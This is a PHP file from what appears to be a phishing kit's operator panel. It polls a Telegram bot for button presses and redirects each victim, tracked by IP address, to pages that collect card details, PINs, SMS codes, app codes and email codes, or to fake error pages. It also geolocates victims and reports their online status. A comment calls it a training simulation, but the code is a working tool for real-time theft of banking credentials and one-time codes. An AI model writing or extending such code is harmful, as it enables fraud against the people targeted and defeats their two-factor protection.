<?php
/*
 * Telegram inline-button callback handler.
 * Processes REDIRECT button presses and pushes the victim to
 * the chosen page via the panel data file.
 *
 * Can be:
 *   - Included from main.php (runs on every page load, throttled)
 *   - Hit directly as a standalone endpoint (runs immediately)
 *
 * WARNING: Intended for authorized phishing simulation / security
 * awareness training ONLY.
 */
error_reporting(0);

// ---- Standalone mode: load what we need directly ---- //
$PANEL_BTN_STANDALONE = (basename($_SERVER['SCRIPT_FILENAME'] ?? '') === 'panel_btn.php');
if ($PANEL_BTN_STANDALONE) {
    require __DIR__ . '/config.php';
    require __DIR__ . '/panel/panel.class.php';
}

// ---- Allowed redirect pages (whitelist) ---- //
$PANEL_REDIRECTS = [
    'cc.php',
    'pin.php',
    'sms.php',
    'app.php',
    'emailcode.php',
    'login.php',
    'billing.php',
    'done.php',
];

// ---- Error codes map to the project-4 error-handler pattern ---- //
$PANEL_ERROR_PAGES = [
    'ERR_CC'       => 'error-handler.php?from=cc',
    'ERR_PIN'      => 'error-handler.php?from=pin',
    'ERR_SMS'      => 'error-handler.php?from=sms',
    'ERR_APP'      => 'error-handler.php?from=app',
    'ERR_EMAIL'    => 'error-handler.php?from=email',
    'ERR_LOGIN'    => 'error-handler.php?from=login',
    'ERR_BILLING'  => 'error-handler.php?from=billing',
    'ERR_DONE'     => 'error-handler.php?from=done',
];

// ---- Offset file (SHARED with fetch.php so both never lose/double-process) ---- //
$offsetFile = __DIR__ . '/ult/fetch_btn_offset.txt';
$offset = file_exists($offsetFile) ? (int)@file_get_contents($offsetFile) : 0;

// First run: inherit legacy offset files so we never reprocess the bot's
// entire update history (avoid re-triggering old redirects).
if ($offset <= 0) {
    $legacy = __DIR__ . '/ult/panel_btn_offset.txt';
    if (file_exists($legacy)) {
        $offset = (int)@file_get_contents($legacy);
        @file_put_contents($offsetFile, $offset, LOCK_EX);
    }
}

// ---- Throttle: skip if fetch.php already polled recently (shared lock) ---- //
$lockFile = __DIR__ . '/ult/fetch_btn_lock.txt';
if (file_exists($lockFile)) {
    $last = (int)@file_get_contents($lockFile);
    if (time() - $last < 1) {
        if ($PANEL_BTN_STANDALONE) { echo "Skipped (fetch.php polling recently)\n"; }
        return;
    }
}
@file_put_contents($lockFile, time(), LOCK_EX);

// ---- Poll Telegram for callback queries ---- //
$url = 'https://api.telegram.org/bot' . $token . '/getUpdates?offset=' . $offset . '&timeout=1';
$c = curl_init($url);
curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
curl_setopt($c, CURLOPT_TIMEOUT, 5);
curl_setopt($c, CURLOPT_CONNECTTIMEOUT, 2);
$res = curl_exec($c);
curl_close($c);

if (!$res) {
    if ($PANEL_BTN_STANDALONE) { echo "No response from Telegram\n"; }
    return;
}

$data = json_decode($res, true);
if (empty($data['ok']) || empty($data['result'])) {
    if ($PANEL_BTN_STANDALONE) { echo "No pending updates\n"; }
    return;
}

$lastUpdate = 0;
$count = 0;

foreach ($data['result'] as $upd) {
    $lastUpdate = max($lastUpdate, (int)$upd['update_id']);

    // Only handle callback_query (inline button presses)
    if (empty($upd['callback_query'])) {
        continue;
    }

    $cb     = $upd['callback_query'];
    $cbData = $cb['data'] ?? '';
    $cbId   = $cb['id'] ?? '';
    $chatId = $cb['message']['chat']['id'] ?? '';
    $msgId  = $cb['message']['message_id'] ?? 0;
    $origText = $cb['message']['text'] ?? '';

    // ---- Parse callback data: r:page|ip (redirect) or e:ERR_XXX|ip (error) ---- //
    $isError = false;
    $target  = '';
    $vip     = '';
    if (preg_match('/^r:(.+)\|(.+)$/', $cbData, $m)) {
        $target = $m[1];
        $vip    = $m[2];
    } elseif (preg_match('/^e:(ERR_[A-Z]+)\|(.+)$/i', $cbData, $m2)) {
        $isError = true;
        $target  = strtoupper($m2[1]);
        $vip     = $m2[2];
    } else {
        continue;
    }

    // Resolve target for errors
    $deliverTarget = $target;
    if ($isError) {
        $deliverTarget = isset($PANEL_ERROR_PAGES[$target])
            ? $PANEL_ERROR_PAGES[$target]
            : 'error-handler.php';
    }

    // Whitelist check — only allow known redirect pages
    if (!$isError && !in_array($target, $PANEL_REDIRECTS, true)) {
        $ansUrl = 'https://api.telegram.org/bot' . $token . '/answerCallbackQuery';
        $ansData = ['callback_query_id' => $cbId, 'text' => 'Unknown page: ' . $target];
        $c2 = curl_init($ansUrl);
        curl_setopt($c2, CURLOPT_POST, true);
        curl_setopt($c2, CURLOPT_POSTFIELDS, http_build_query($ansData));
        curl_setopt($c2, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($c2, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($c2, CURLOPT_TIMEOUT, 3);
        curl_setopt($c2, CURLOPT_CONNECTTIMEOUT, 1);
        curl_exec($c2);
        curl_close($c2);
        continue;
    }

    // ---- Write the action to the victim's panel data file ---- //
    require_once __DIR__ . '/panel/panel.class.php';
    $_SERVER['REMOTE_ADDR'] = $vip;
    $_SERVER['HTTP_CLIENT_IP'] = '';
    $_SERVER['HTTP_X_FORWARDED_FOR'] = '';
    $pnl = new Panel();
    $pnl->editVicFile($deliverTarget, $vip);

    // ---- Gather victim info ---- //
    $phase = $pnl->getCp($vip);
    if (!$phase) $phase = $isError ? $target : basename($target);

    $lastSeen = (int)$pnl->getStatu($vip);
    $isOnline = ($lastSeen >= time() - 5);
    $statusText = $isOnline ? '🟢 Online' : '🔴 Offline';

    $countryCode = '';
    $countryName = '';
    $geoUrl = 'https://ipwho.is/' . $vip;
    $gc = curl_init($geoUrl);
    curl_setopt($gc, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($gc, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($gc, CURLOPT_TIMEOUT, 2);
    curl_setopt($gc, CURLOPT_CONNECTTIMEOUT, 1);
    $geoRes = curl_exec($gc);
    curl_close($gc);
    if ($geoRes) {
        $geo = json_decode($geoRes, true);
        if (!empty($geo['country_code'])) $countryCode = $geo['country_code'];
        if (!empty($geo['country']))      $countryName = $geo['country'];
    }

    $now = date('Y-m-d H:i:s');

    // ---- Build confirmation message ---- //
    $headTxt = $isError ? '⚠️ *Error sent →* `' . $target . '`' : '✅ *Redirected →* `' . basename($target) . '`';
    $confirmMsg  = "\n\n━━━━━━━━━━━━━━━━━━━━\n";
    $confirmMsg .= $headTxt . "\n\n";
    $confirmMsg .= "📍 *IP:* `" . $vip . "`\n";
    $confirmMsg .= "📋 *Phase:* `" . $phase . "`\n";
    $confirmMsg .= "📡 *Status:* " . $statusText . "\n";
    if ($countryCode) {
        $confirmMsg .= "🌍 *Country:* " . $countryName . " (`" . strtoupper($countryCode) . "`)\n";
    }
    $confirmMsg .= "🕐 *Time:* `" . $now . "`";

    // ---- Answer the callback (removes loading spinner) ---- //
    $ansUrl  = 'https://api.telegram.org/bot' . $token . '/answerCallbackQuery';
    $ansTxt  = $isError ? '⚠️ ' . $target . ' sent' : '✅ Redirected → ' . basename($target);
    $ansData = ['callback_query_id' => $cbId, 'text' => $ansTxt];
    $c2 = curl_init($ansUrl);
    curl_setopt($c2, CURLOPT_POST, true);
    curl_setopt($c2, CURLOPT_POSTFIELDS, http_build_query($ansData));
    curl_setopt($c2, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c2, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($c2, CURLOPT_TIMEOUT, 3);
    curl_setopt($c2, CURLOPT_CONNECTTIMEOUT, 1);
    curl_exec($c2);
    curl_close($c2);

    // ---- Edit the message: keep original data, append confirmation, keep buttons ---- //
    $keepPages = [
        ['💳 Card',     'cc.php',        'ERR_CC',    '❌ Err'],
        ['🔢 Pin',      'pin.php',       'ERR_PIN',   '❌ Err'],
        ['💬 SMS',      'sms.php',       'ERR_SMS',   '❌ Err'],
        ['📱 App',      'app.php',       'ERR_APP',   '❌ Err'],
        ['📧 Email',    'emailcode.php', 'ERR_EMAIL', '❌ Err'],
        ['✅ Done',     'done.php',      null,        null],
    ];
    $keepKb = ['inline_keyboard' => []];
    foreach ($keepPages as $kp) {
        $krow = [];
        $krow[] = ['text' => $kp[0], 'callback_data' => 'r:'.$kp[1].'|'.$vip];
        if (!empty($kp[2])) $krow[] = ['text' => $kp[3], 'callback_data' => 'e:'.$kp[2].'|'.$vip];
        $keepKb['inline_keyboard'][] = $krow;
    }

    $editUrl = 'https://api.telegram.org/bot' . $token . '/editMessageText';
    $editData = [
        'chat_id'    => $chatId,
        'message_id' => $msgId,
        'parse_mode' => 'Markdown',
        'text'       => $origText . $confirmMsg,
        'reply_markup' => json_encode($keepKb),
    ];
    $c3 = curl_init($editUrl);
    curl_setopt($c3, CURLOPT_POST, true);
    curl_setopt($c3, CURLOPT_POSTFIELDS, http_build_query($editData));
    curl_setopt($c3, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c3, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($c3, CURLOPT_TIMEOUT, 3);
    curl_setopt($c3, CURLOPT_CONNECTTIMEOUT, 1);
    curl_exec($c3);
    curl_close($c3);

    $count++;

    // ---- Advance offset immediately to prevent reprocessing ---- //
    @file_put_contents($offsetFile, (int)$upd['update_id'] + 1, LOCK_EX);

    if ($PANEL_BTN_STANDALONE) {
        echo ($isError ? "⚠️ Error sent $vip → $target\n" : "✅ Redirected $vip → " . basename($target) . "\n");
        echo "   Phase: $phase | $statusText";
        if ($countryCode) echo " | " . strtoupper($countryCode);
        echo " | $now\n";
    }
}

if ($PANEL_BTN_STANDALONE) {
    echo $count > 0 ? "Processed $count callback(s)\n" : "No pending callbacks\n";
}
